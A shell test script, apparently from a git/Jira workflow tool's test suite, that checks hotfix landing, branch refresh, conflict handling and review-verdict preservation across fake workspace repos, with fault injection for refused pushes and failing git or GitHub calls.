cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$ST/.jst/"; git -C "$ST" config fetch.recurseSubmodules false
mkset XX-52 "Stale checkout" 94; M94=$(ctl merge acme/app 94)
is "  …XX-52 landed after the stale checkout was cloned" "$(field "$(lab XX-52)" result)" landed
L52=$(tip parent feature/XX-52-stale-checkout); cp -a "$ST" "$ST0"
is "  …the stale checkout hasn't app's merge commit" "$(git -C "$ST/app" cat-file -t "$M94" 2>/dev/null || echo missing)" missing
SWEEP_DIR="$ST" SWEEP_FRESH="$ST0" sweep "XX-52's lander commit, read where app's merge commit must be fetched first" lander "$L52"
is "  …that sweep took the fetch-then-look-again path (app fetched, then read again)" \
  "$(grep -E "/stale/app fetch -q origin\$" "$LAB/sweep/plain-trace" | wc -l | tr -d ' ') $(grep -c "/stale/app cat-file --batch-check" "$LAB/sweep/plain-trace")" "1 2"
rm -rf "$ST" "$ST0"; git --git-dir "$R/parent.git" update-ref refs/heads/development "$DEV"
fi   # section 5

# --- 5b. a hotfix with members (JSW-149): each repo's production branch its base, the lander into the root's ---------
if section 5b; then
echo "5b. a hotfix with members: each member's PR into its own production, the lander into the workspace's production"
mkworld wh app server
# server's production is called live (its own stack.d/stack.conf, JSW-148, JSW-151): the names differ per repo.
SV=$(push_change server development stack.d/stack.conf "$(printf 'MEMBERS=none\nBASE_BRANCH=development\nPRODUCTION_BRANCH=live\nRELEASE_BUMP=minor\nRELEASE_MEMBERS=none')")
pointer development server "$SV"
git -C "$MAIN" pull -q origin development; git -C "$MAIN" submodule update -q --init
# Released: each repo's production at development's tip; then the sprint goes on, unreleased.
git --git-dir "$R/parent.git" branch main development
git --git-dir "$R/app.git" branch main development; git --git-dir "$R/server.git" branch live development
push_change app development sprint.txt unreleased >/dev/null
# The hotfix, as the assigner cuts it (5C, 6A): hotfix/ in the root from main, each member's from its own production.
H=hotfix/XX-70-prod-fix
ctl issue XX-70 Bug "Prod fix"; git --git-dir "$R/parent.git" branch "$H" main
push_change app "$H" fix.txt fix main >/dev/null; push_change server "$H" fix.txt fix live >/dev/null
ctl pr acme/app 71 "$H" main; ctl pr acme/server 72 "$H" live
for m in app server; do ctl status "$(tip "$m" "$H")" jsw/review success "v1 approved · reviewer · run app:701"; done
is "hotfix: both member PRs approved, each on its own production: merge them, then land" "$(nx XX-70)" "approved merge user"
is "  …next's base is the root's production, each row its repo's own" \
  "$(rpo "$MAIN" next XX-70 --role reviewer | sed -n 's/^base=//p'; rpo "$MAIN" next XX-70 --role reviewer | awk -F'\t' '$3 ~ /^[0-9]+$/ { print $1, $5 }')" \
  "main
app main
server live"
# A member PR into its development instead: off its base, stopped (the hotfix never takes the sprint's base).
ctl pr acme/app 73 "$H" development
is "  …a second PR into a member's development: stopped" "$(nx XX-70 state code)" "stopped several-open"
ctl close acme/app 73 >/dev/null
M71=$(ctl merge acme/app 71); M72=$(ctl merge acme/server 72)
is "  …both merged into their production: landing, the lander's" "$(nx XX-70)" "landing land script"
out=$(lab XX-70); LH=$(tip parent "$H")
is "the lander: one commit on the root's hotfix branch, on main's tip, nothing but the two pointers" \
  "$(field "$out" result) $(git --git-dir "$R/parent.git" rev-parse "$LH^1") $(git --git-dir "$R/parent.git" diff --name-only main "$LH" | paste -sd' ' -)" \
  "landed $(tip parent main) app server"
is "  …each pointer its PR's merge commit, on that member's production" \
  "$(git --git-dir "$R/parent.git" ls-tree "$LH" app server | awk '{ print $3 }' | paste -sd' ' -) $(git --git-dir "$R/app.git" merge-base --is-ancestor "$M71" main && echo main) $(git --git-dir "$R/server.git" merge-base --is-ancestor "$M72" live && echo live)" \
  "$M71 $M72 main live"
NH=$(python3 -c "import json; print(max(p['number'] for p in json.load(open('$FAKE_STATE/gh.json'))['repos']['acme/parent']['prs'] if p['head'] == '$H'))")
is "  …its landing PR opened into the root's production, main" \
  "$(python3 -c "import json; p=[p for p in json.load(open('$FAKE_STATE/gh.json'))['repos']['acme/parent']['prs'] if p['number']==$NH][0]; print(p['base'], p['title'])")" \
  "main XX-70: Prod fix"
is "  …its head covered (nothing of the root's own under it): merging, the user's" \
  "$(nx XX-70) $(rpo "$MAIN" next XX-70 --role reviewer | awk -F'\t' '$1 == "." { print $5, $7 }')" "merging merge user main success"
is "land --check --base main: a lander commit, each member PR merged into its own production" \
  "$(rpo "$MAIN" land --check --commit "$LH" --base main | grep -E '^(app|server)|^check=' | cut -f1,4)" \
  "app	ok: $H merged into main
server	ok: $H merged into live
check=lander: 1 lander commit(s) of XX-70"
is "  …checked against development instead: not a lander commit (a hotfix's pins are production's)" \
  "$(rpo "$MAIN" land --check --commit "$LH" | tail -1)" "check=not-lander: app#71 merged into main, not app's base"
is "  …land again: nothing to do" "$(field "$(lab XX-70)" result)" nothing
ctl merge acme/parent "$NH" >/dev/null
is "  …the landing PR merged into main: merged, ready for Done" "$(nx XX-70 state notice)" "merged ready-for-done"
is "  …main records each member's merge commit, development none of it" \
  "$(git --git-dir "$R/parent.git" ls-tree main app server | awk '{ print $3 }' | paste -sd' ' -) $(git --git-dir "$R/parent.git" ls-tree development app | awk '{ print $3 }' | grep -c "$M71")" \
  "$M71 $M72 0"
fi   # section 5b

# --- 6. refresh (JSW-89, stories-spec.md §7, §8): R1–R6, members first, the pointer recipe, refresh features ---------
if section 6; then
echo "6. refresh: clean (the approval kept), refresh-broke-gates, a conflict pushes nothing anywhere, a story's conflict a refresh feature (once), a story with members that stuck at refresh"
# did <advance's output> — its did= lines, short: the verb, the key, what it did (and the refresh feature's key)

# A single repo. R6, by hand: an approved single issue behind development (at gates: information until then).
mkworld wf
ctl issue XX-70 Task "Behind"; B70=feature/XX-70-behind
push_change parent "$B70" work.txt w >/dev/null; ctl pr acme/parent 71 "$B70" development
O70=$(tip parent "$B70"); ctl status "$O70" jsw/review success "v1 approved · reviewer · run app:601"
push_change parent development dev.txt moved >/dev/null
is "single repo: approved and behind development: still approved (refreshed at gates, never by itself)" "$(nx XX-70 state behind)" "approved yes"
contract_run repos-next single-behind rpc "$MAIN" next XX-70 --role reviewer   # behind=yes: development moved, a clean merge
out=$(rf XX-70); N70=$(tip parent "$B70")
is "R6, by hand: merged clean and pushed, its parents the branch and development" \
  "$(field "$out" result) $(git --git-dir "$R/parent.git" rev-parse "$N70^1" "$N70^2" | paste -sd' ' -)" "refreshed $O70 $(tip parent development)"
is "  …the approval kept on the new head by the script, saying why" "$(field "$out" kept); $(review_desc "$N70")" \
  "parent#71 ${N70:0:12} success; v1 approved · reviewer · run app:601 · kept over a clean refresh of ${O70:0:12}"
is "  …still approved, and current" "$(nx XX-70 state behind)" "approved no"
is "  …again: nothing to refresh" "$(field "$(rf XX-70)" result)" current
setenv JST_CI_REQUIRED ci.yml; ctl run acme/parent "$N70" ci.yml completed failure
is "refresh-broke-gates: CI red on the refresh an approval was kept over: stopped, the user's" "$(nx XX-70 state action who code)" "stopped decide user refresh-broke-gates"
setenv JST_CI_REQUIRED ""
# A real conflict: nothing pushed; the issue reads conflict.
ctl issue XX-71 Task "Clashes"; B71=feature/XX-71-clashes
push_change parent "$B71" core/models.py mine >/dev/null; ctl pr acme/parent 72 "$B71" development
push_change parent development core/models.py theirs >/dev/null
T71=$(tip parent "$B71"); out=$(rf XX-71)
is "a conflict: nothing pushed, its files named; the issue reads conflict, resolve" \
  "$(field "$out" result); $(field "$out" files); $(tip parent "$B71"); $(nx XX-71 state action)" "conflict; parent: core/models.py; $T71; conflict resolve"
# A story whose branch conflicts with development: a refresh feature, created once, cut from the story's branch (R4).
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80; SB80=feature/XX-80-solo
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece "$SB80"; ctl merge acme/parent 81 >/dev/null
push_change parent development core/models.py "dev again" >/dev/null
is "R4: every feature merged, development conflicts with the story: refresh, the script's" "$(nx XX-80)" "refresh refresh script"
S80=$(tip parent "$SB80"); out=$(rp "$MAIN" advance XX-80 --role assigner)
is "  …advance creates its refresh feature and ends its step there; nothing pushed onto the story" \
  "$(did "$out"); $(tip parent "$SB80")" "did=refresh XX-80 refresh-feature XX-82; $S80"
is "  …assigned to the executor in the same create (JSW-117: its run starts at check_assignee)" "$(assignee_of XX-82)" "acct:e@example.invalid"
is "  …the machine's own record of it (refs/jsw/created/XX-80), read by the next search" \
  "$(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/created/XX-80 | grep -c '^created=refresh-XX-80-[0-9a-f]* XX-82 [0-9]')" 1
out=$(rp "$MAIN" advance XX-80 --role assigner)
is "  …the next advance cuts it from the story's branch" "$(did "$out")" "did=cut XX-82 feature/XX-82-refresh-development-into-the-story"
is "  …the story collects again, waiting for it" "$(nx XX-80 state)" collecting
rp "$MAIN" advance XX-80 --role assigner >/dev/null; rf XX-80 >/dev/null
is "  …advance and refresh again: still one refresh feature (the keyed create)" \
  "$(python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))")" 1

# A workspace: a member conflict pushes nothing in any repo; a clean feature refresh (R2) goes members first.
mkworld wm app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; ctl issue XX-42 Subtask "The second" XX-40
ctl issue XX-43 Subtask "The third" XX-40; SB=feature/XX-40-the-story
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app feature/XX-42-the-second README.md second >/dev/null; ctl pr acme/app 13 feature/XX-42-the-second "$SB"
push_change app feature/XX-43-the-third third.txt third >/dev/null; ctl pr acme/app 14 feature/XX-43-the-third "$SB"
O43=$(tip app feature/XX-43-the-third); ctl status "$O43" jsw/review success "v1 approved · reviewer · run app:602"
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl merge acme/app 12 >/dev/null; land_merge XX-41
is "workspace: XX-41 landed, XX-42 conflicts with it in app: conflict" "$(nx XX-42 state action)" "conflict resolve"
A42=$(tip app feature/XX-42-the-second); P42=$(tip parent feature/XX-42-the-second); out=$(rf XX-42)
is "  …refresh: a member conflict pushes nothing in any repo (the root merged clean, and wasn't pushed either)" \
  "$(field "$out" result); $(tip app feature/XX-42-the-second) $(tip parent feature/XX-42-the-second)" "conflict; $A42 $P42"
is "R2: XX-43 approved and behind the story's branch: refreshed by the script" "$(nx XX-43)" "approved refresh script"
out=$(rp "$MAIN" advance XX-40 --role assigner); N43=$(tip app feature/XX-43-the-third); R43=$(tip parent feature/XX-43-the-third)
is "  …advance refreshes it, members first: app's a clean merge of the story's app pointer; the root, with nothing of its own, moved to the story's" \
  "$(did "$out" | grep XX-43); $(git --git-dir "$R/app.git" rev-parse "$N43^1" "$N43^2" | paste -sd' ' -); $R43" \
  "did=refresh XX-43 refreshed; $O43 $(git --git-dir "$R/parent.git" ls-tree "$(tip parent "$SB")" app | awk '{ print $3 }'); $(tip parent "$SB")"
is "  …the approval kept on app's new head: approved, current" "$(nx XX-43 state action behind)" "approved merge no"

# The story with members that stuck at refresh (JSW-88 run 447, finding B): its member PR merged, development moved.
mkworld wsr app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
story_at_landing
push_change parent development notes.txt "another issue's root work" >/dev/null
is "a story with members, its member PR merged, development moved: R5, the Land refreshes it" "$(nx XX-40)" "refresh refresh user"
S30=$(tip parent "$SB"); out=$(lab XX-40); L30=$(tip parent "$SB")
is "  …land refreshes it first (R5), then lands: the pointer on the story's landing PR (it stuck here before)" \
  "$(field "$out" result) $(git --git-dir "$R/parent.git" ls-tree "$L30" app | awk '{ print $3 }')" "landed $M20"
is "  …under the lander commit, the refresh: a clean merge of development into the story's branch" \
  "$(git --git-dir "$R/parent.git" rev-parse "$L30^1^1" "$L30^1^2" | paste -sd' ' -)" "$S30 $(tip parent development)"
is "  …merging: the landing PR's head covered (the approval kept over the refresh), no foreign commit" \
  "$(nx XX-40) $(rpo "$MAIN" next XX-40 --role reviewer | awk -F'\t' '$1 == "." { print $7 }')" "merging merge user success"
ctl merge acme/parent 30 >/dev/null
is "  …the landing PR merged: the story is merged" "$(nx XX-40 state)" merged
# Pointer only: development's own app pointer moved past the story's (it contains it). advance refreshes (the recipe).
mkworld wsp app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
story_at_landing
OTHER=$(push_change app development other.txt "another issue's app work"); pointer development app "$OTHER"
is "pointer only: development records app past the story's pointer: R5, the Land's refresh" "$(nx XX-40)" "refresh refresh user"
S30=$(tip parent "$SB"); out=$(rp "$MAIN" advance XX-40 --role reviewer)
is "  …advance leaves R5 to the Land (never on every push to development)" "$(did "$out"); $(tip parent "$SB")" "; $S30"
out=$(lab XX-40)
is "  …land refreshes it by the recipe (app at the pointer containing both), nothing left to land, no stray branch: merging" \
  "$(field "$out" result); $(git --git-dir "$R/parent.git" ls-tree "$(tip parent "$SB")" app | awk '{ print $3 }'); $(nx XX-40); $(git --git-dir "$R/parent.git" for-each-ref --format='%(refname:short)' refs/heads | grep -Ecv '^(development|feature/XX-4[01]-)')" \
  "nothing; $OTHER; merging merge user; 0"
fi   # section 6

# --- 7. JSW-89 review (run 489): each failed on 2c3b323 -------------------------------------------------------
if section 7; then
echo "7. JSW-89 review findings"
RSB=feature/XX-40-the-story; R41=feature/XX-41-the-first; R42=feature/XX-42-the-second
one_feature_landed() { # a story with members; XX-41 changed app, merged and landed
  ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
  rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
  push_change app $R41 first.txt first >/dev/null; ctl pr acme/app 12 $R41 "$RSB"; okd "$(tip app $R41)"
  ctl merge acme/app 12 >/dev/null; land_merge XX-41; }

# 1. A member branch with no work of its own gets an empty merge commit.
mkworld r1 app lib
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; ctl issue XX-42 Subtask "The second" XX-40
rp "$MAIN" cut XX-40 --role assigner --add "app lib" >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app $R42 second.txt second >/dev/null; ctl pr acme/app 13 $R42 "$RSB"; okd "$(tip app $R42)"
push_change lib $R41 first.txt first >/dev/null; ctl pr acme/lib 12 $R41 "$RSB"; okd "$(tip lib $R41)"
ctl merge acme/lib 12 >/dev/null; land_merge XX-41
rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "1a. R2: a sibling landed in a member this feature never touched: still approved" "$(nx XX-42 state action code)" "approved merge -"
mkworld r1b app lib
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
rp "$MAIN" cut XX-40 --role assigner --add "app lib" >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app $R41 first.txt first >/dev/null; ctl pr acme/app 12 $R41 "$RSB"; okd "$(tip app $R41)"; ctl merge acme/app 12 >/dev/null; land_merge XX-41
L=$(push_change lib development lib.txt "another issue"); pointer development lib "$L"
rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "1b. R4: a member the story never touched moves to what development records, no commit of its own" "$(tip lib $RSB)" "$L"

# 2. The root push refused once after the member's succeeded: the story can never be refreshed again.
mkworld r2 app; one_feature_landed
L=$(push_change app development other.txt "another issue"); pointer development app "$L"
printf '#!/bin/sh\nwhile read o n r; do if [ "$r" = refs/heads/%s ] && [ -f %s/block ]; then rm %s/block; exit 1; fi; done\n' "$RSB" "$W" "$W" > "$R/parent.git/hooks/pre-receive"
chmod +x "$R/parent.git/hooks/pre-receive"; touch "$W/block"
rp "$MAIN" advance XX-40 --role assigner >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "2. a refresh half pushed is finished by the next one: the root records the member's refreshed head" \
  "$(git --git-dir "$R/parent.git" ls-tree "$(tip parent $RSB)" app | awk '{ print $3 }')" "$(tip app $RSB)"

# 3. land (R5) with every refresh push refused prints nothing and exits 0.
mkworld r3 app; one_feature_landed
for r in parent app; do ctl status "$(tip $r $RSB)" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 $RSB development; ctl pr acme/parent 30 $RSB development
for r in parent app; do okd "$(tip $r $RSB)"; done; ctl merge acme/app 20 >/dev/null
push_change parent development notes.txt "root work" >/dev/null
printf '#!/bin/sh\nwhile read o n r; do [ "$r" = refs/heads/%s ] && exit 1; done; exit 0\n' "$RSB" > "$R/parent.git/hooks/pre-receive"; chmod +x "$R/parent.git/hooks/pre-receive"
out=$(rp "$MAIN" land XX-40 --role reviewer)
is "3. land always says its result" "$(field "$out" result) $(printf '%s\n' "$out" | tail -1)" "refused exit=1"

# 4. A changes-requested verdict is lost by R2.
mkworld r4
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; ctl issue XX-42 Subtask "The second" XX-40
rp "$MAIN" advance XX-40 --role assigner >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change parent $R42 second.txt second >/dev/null; ctl pr acme/parent 42 $R42 "$RSB"
ctl status "$(tip parent $R42)" jsw/review failure "v1 changes requested · reviewer · run app:700"
push_change parent $R41 first.txt first >/dev/null; ctl pr acme/parent 41 $R41 "$RSB"; ctl merge acme/parent 41 >/dev/null
rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "4. changes requested survives a clean refresh: still the executor's turn" "$(nx XX-42)" "in-progress execute model"

# 5. Jira's search not yet showing the issue just created: one advance makes three refresh features.
python3 - "$FAKES" "$LAB/lag_fakes.py" <<'PY'
import sys
s = open(sys.argv[1]).read()
s = s.replace('keys = jql_match(st, query.get("jql", [""])[0])\n', 'keys = jql_match(st, query.get("jql", [""])[0])\n        if keys is not None:\n            seen = query.get("reconcileIssues", [])\n            keys = [k for k in keys if not st["issues"][k].get("fresh") or str(st["issues"][k]["id"]) in seen]\n')
s = s.replace('"labels": f.get("labels", []), "status": "To Do"}\n        save', '"labels": f.get("labels", []), "status": "To Do", "fresh": bool(st.get("lag"))}\n        save')
open(sys.argv[2], "w").write(s)
PY
cp "$BIN/curl" "$LAB/curl.orig"; printf '#!/bin/sh\nexec python3 %s curl "$@"\n' "$LAB/lag_fakes.py" > "$BIN/curl"
mkworld r5
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80; SB80=feature/XX-80-solo
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece "$SB80"; ctl merge acme/parent 81 >/dev/null
push_change parent development core/models.py "dev again" >/dev/null
ctl jset lag true; rp "$MAIN" advance XX-80 --role assigner >/dev/null
is "5. one refresh feature, whatever Jira's search shows yet" \
  "$(python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))")" 1
cp "$LAB/curl.orig" "$BIN/curl"

# 6. development's workspace records a member commit the member lacks: refresh merges the member's own tip.
mkworld r6 app; one_feature_landed
T=$(push_change app development tip.txt "never recorded"); pointer development app "$(sha40 dead)"
nx XX-40 >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "6. never the member's own tip" "$(git --git-dir "$R/app.git" merge-base --is-ancestor "$T" "$(tip app $RSB)" && echo merged || echo untouched)" untouched

# 7. rv_check says verified when git diff-tree fails.
mkdir -p "$LAB/rv"; (
  cd "$LAB/rv"; export GIT_CONFIG_GLOBAL="$LAB/rv.gc"; printf '[user]\n\temail=t@t\n\tname=t\n[init]\n\tdefaultBranch=development\n' > "$GIT_CONFIG_GLOBAL"
  git init -q .; echo a > a; git add -A; git commit -qm init; git checkout -qb f; echo m > mine; git add -A; git commit -qm mine
  git checkout -q development; echo d > dev; git add -A; git commit -qm dev
  git checkout -q f; git merge -q --no-commit --no-ff development >/dev/null 2>&1; echo smuggled > extra; git add -A; git commit -qm refresh
  . "$P/machine/refresh.sh"
  git() { case " $* " in *" diff-tree "*) return 128 ;; esac; command git "$@"; }
  rv_check "$LAB/rv" "$(command git rev-parse HEAD)" development; echo $? > "$LAB/rv.rc"
)
is "7. an unreadable tree comparison is not a verified refresh" "$([ "$(cat "$LAB/rv.rc")" != 0 ] && echo not-verified || echo verified)" not-verified
fi   # section 7

# --- 7b. JSW-89 revision 1: more of the same shape, each tested --------------------------------------------------------
if section 7b; then
echo "7b. refresh: every git and gh exit on a verdict path checked, land and the keyed create on their other ways out"
# rv_check: a pointer entry that can't be read is not a verified refresh either.
(
  cd "$LAB/rv"; export GIT_CONFIG_GLOBAL="$LAB/rv.gc"; . "$P/machine/refresh.sh"
  git() { case " $* " in *" ls-tree "*) return 128 ;; esac; command git "$@"; }
  rv_check "$LAB/rv" "$(command git rev-parse HEAD)" development; echo $? > "$LAB/rv2.rc"
)
is "7b. rv_check: an unreadable tree entry is not a verified refresh" "$([ "$(cat "$LAB/rv2.rc")" != 0 ] && echo not-verified || echo verified)" not-verified

# 4b. GitHub refuses the kept verdict: refresh says so and exits 1 (never a verdict lost in silence).
mkworld r4b
ctl issue XX-70 Task "Behind"; B70=feature/XX-70-behind
push_change parent "$B70" work.txt w >/dev/null; ctl pr acme/parent 71 "$B70" development
ctl status "$(tip parent "$B70")" jsw/review success "v1 approved · reviewer · run app:601"
push_change parent development dev.txt moved >/dev/null
cp "$BIN/gh" "$LAB/gh.orig"
printf '#!/bin/sh\ncase " $* " in *" -X POST "*"/statuses/"*) echo "gh: Forbidden (HTTP 403)" >&2; exit 1 ;; esac\nexec python3 %s gh "$@"\n' "$FAKES" > "$BIN/gh"
out=$(rf XX-70)
cp "$LAB/gh.orig" "$BIN/gh"
is "4b. the kept verdict refused by GitHub: refresh pushed, says so, exit 1" \
  "$(field "$out" result) $(printf '%s\n' "$out" | grep -c '^error=parent#71: GitHub refused the kept jsw/review') $(printf '%s\n' "$out" | tail -1)" "refreshed 1 exit=1"

# 3b. land (R5): the story conflicts with development in a member: its refresh feature, once; land lands nothing.
mkworld r3b app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app "$R41" core/models.py story >/dev/null; ctl pr acme/app 12 "$R41" "$RSB"; okd "$(tip app "$R41")"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip $r $RSB)" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$RSB" development; ctl pr acme/parent 30 "$RSB" development; for r in parent app; do okd "$(tip $r $RSB)"; done
pointer development app "$(push_change app development core/models.py dev)"
is "3b. the story's PRs open, development conflicts in app: R5, the Land's" "$(nx XX-40)" "refresh refresh user"
S30=$(tip parent "$RSB"); A30=$(tip app "$RSB"); out=$(rp "$MAIN" land XX-40 --role reviewer)
is "  …land: the refresh feature created, nothing landed, nothing pushed" \
  "$(field "$out" result) $(field "$out" reason | grep -c 'its refresh feature XX-42 resolves it first') $(tip parent "$RSB") $(tip app "$RSB") $(printf '%s\n' "$out" | tail -1)" \
  "nothing 1 $S30 $A30 exit=0"
rp "$MAIN" land XX-40 --role reviewer >/dev/null
is "  …land again: still one refresh feature" \
  "$(python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))")" 1

# 5b. A create recorded with no issue in Jira's search yet (a crash after the intent, or the search lagging): never a
# second create while it may settle; once JST_CREATE_SETTLE has passed and its label is still unfound, created once.
mkworld r5b
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80; SB80=feature/XX-80-solo
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece "$SB80"; ctl merge acme/parent 81 >/dev/null
DEV=$(push_change parent development core/models.py "dev again")
intent "$(date +%s)"
is "5b. a create recorded a moment ago, its issue not in the search: pending, said, nothing created" \
  "$(rp "$MAIN" advance XX-80 --role assigner | grep -c 'was being created') $(nrefresh)" "1 0"
intent "$(( $(date +%s) - 3600 ))"
rp "$MAIN" advance XX-80 --role assigner >/dev/null
is "  …recorded an hour ago, its label still unfound: created, once" "$(nrefresh)" 1
# 5c. The intent recorded under an earlier development tip (a crash, then development moved): another key now, but the
# earlier create may still show up, so nothing is created while it may settle.
mkworld r5c
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80; SB80=feature/XX-80-solo
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece "$SB80"; ctl merge acme/parent 81 >/dev/null
DEV=$(push_change parent development core/models.py "dev again"); intent "$(date +%s)"
push_change parent development other.txt "development moves on" >/dev/null
is "5c. a create recorded under an earlier tip, not settled: pending, said, nothing created" \
  "$(rp "$MAIN" advance XX-80 --role assigner | grep -c 'was being created') $(nrefresh)" "1 0"
fi   # section 7b

# --- 8. JSW-89 re-review (run 493): each failed on 94e6e65 ---------------------------------------------------------
if section 8; then
echo "8. JSW-89 re-review: one git call failing, and the revision's new paths"
okd() { ctl status "$1" jsw/review success "v1 approved · reviewer · run app:1"; }
# The failing git must still run every other call: one that can't start (a shebang the system lacks: bash:3.2 has no
# /bin/bash) would make every "nothing was pushed" pass for nothing.
# a story with the member app: XX-41 changed app, merged and landed
VSB=feature/XX-40-the-story; V41=feature/XX-41-the-first; V42=feature/XX-42-the-second
# 8a. A single repo: the story's PR under review, development moves. next says "refresh by user: repos.sh land", land
# answers "nothing" without a read, advance leaves it: the review is never offered again.
mkworld v1; setenv JST_QA off; SB60=feature/XX-60-solo-story
ctl issue XX-60 Story "Solo story"; ctl issue XX-61 Subtask "Base piece" XX-60
rp "$MAIN" advance XX-60 --role assigner >/dev/null
push_change parent feature/XX-61-base-piece base.txt b >/dev/null; ctl pr acme/parent 41 feature/XX-61-base-piece $SB60; ctl merge acme/parent 41 >/dev/null
ctl pr acme/parent 90 $SB60 development
push_change parent development dev.txt moved >/dev/null
# (Revision 2: in a single repo, repos.sh land has nothing to land, so next names what acts there: JSW-91, the Land,
# user.sh land, whose R5 refreshes the story in every layout.)
cmd=$(field "$(rpo "$MAIN" next XX-60 --role reviewer)" reason | sed -n 's/.*(R5: user\.sh \(land XX-60\))$/\1/p')
is "8a. single repo: next names what acts at R5 (user.sh land: repos.sh land has nothing to land there)" "$cmd" "land XX-60"
ur "$MAIN" $cmd >/dev/null
is "  …which refreshes the story, and its review is asked for again" "$(nx XX-60)" "in-review review model"

# 8b. GitHub refuses one re-post: the next refresh reads current and the verdict is gone for good.
mkworld v2
ctl issue XX-70 Task "Behind"; B70=feature/XX-70-behind
push_change parent "$B70" work.txt w >/dev/null; ctl pr acme/parent 71 "$B70" development
ctl status "$(tip parent "$B70")" jsw/review failure "v1 changes requested · reviewer · run app:700"
push_change parent development dev.txt moved >/dev/null
cp "$BIN/gh" "$LAB/gh.orig"
printf '#!/bin/sh\ncase " $* " in *" -X POST "*"/statuses/"*) echo "gh: HTTP 503" >&2; exit 1 ;; esac\nexec python3 %s gh "$@"\n' "$FAKES" > "$BIN/gh"
rp "$MAIN" refresh XX-70 --role executor >/dev/null
cp "$LAB/gh.orig" "$BIN/gh"
rp "$MAIN" refresh XX-70 --role executor >/dev/null
is "8b. a verdict whose re-post failed is posted by the next refresh: still the executor's turn" "$(nx XX-70)" "in-progress execute model"

# 8c. A create recorded with no result (a failed or crashed create) stops advance altogether: ready features aren't cut
# (§8, R1: a story's conflict never blocks new cuts).
mkworld v3
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80; V80=feature/XX-80-solo
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece $V80; ctl merge acme/parent 81 >/dev/null
VDEV=$(push_change parent development core/models.py "dev again")
ctl issue XX-83 Subtask "Another piece" XX-80
c=$(printf 'jsw created XX-80\n\ncreating=refresh-XX-80-%s %s\n' "${VDEV:0:12}" "$(date +%s)" | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
git --git-dir "$R/parent.git" update-ref refs/jsw/created/XX-80 "$c"
rp "$MAIN" advance XX-80 --role assigner >/dev/null
is "8c. a pending create holds the create, not the cuts" "$(git --git-dir "$R/parent.git" branch --list 'feature/XX-83*' | wc -l | tr -d ' ')" 1

# 8d. One failed for-each-ref on the root: the member is pushed with its own, unrecorded story tip, "refreshed".
mkworld v4 app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; ctl issue XX-42 Subtask "The second" XX-40
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app $V42 second.txt second >/dev/null; ctl pr acme/app 13 $V42 $VSB; okd "$(tip app $V42)"
push_change app $V41 first.txt first >/dev/null; ctl pr acme/app 12 $V41 $VSB; okd "$(tip app $V41)"; ctl merge acme/app 12 >/dev/null
T=$(tip app $V42)
gitfail '*"-C '"$MAIN"' for-each-ref --format=%(refname:short) %(objectname) refs/remotes/origin "*'
out=$(rf XX-42); gitok
is "8d. a failed branch listing is never a push" "$(tip app $V42) $(printf '%s\n' "$out" | grep -c '^result=refreshed')" "$T 0"

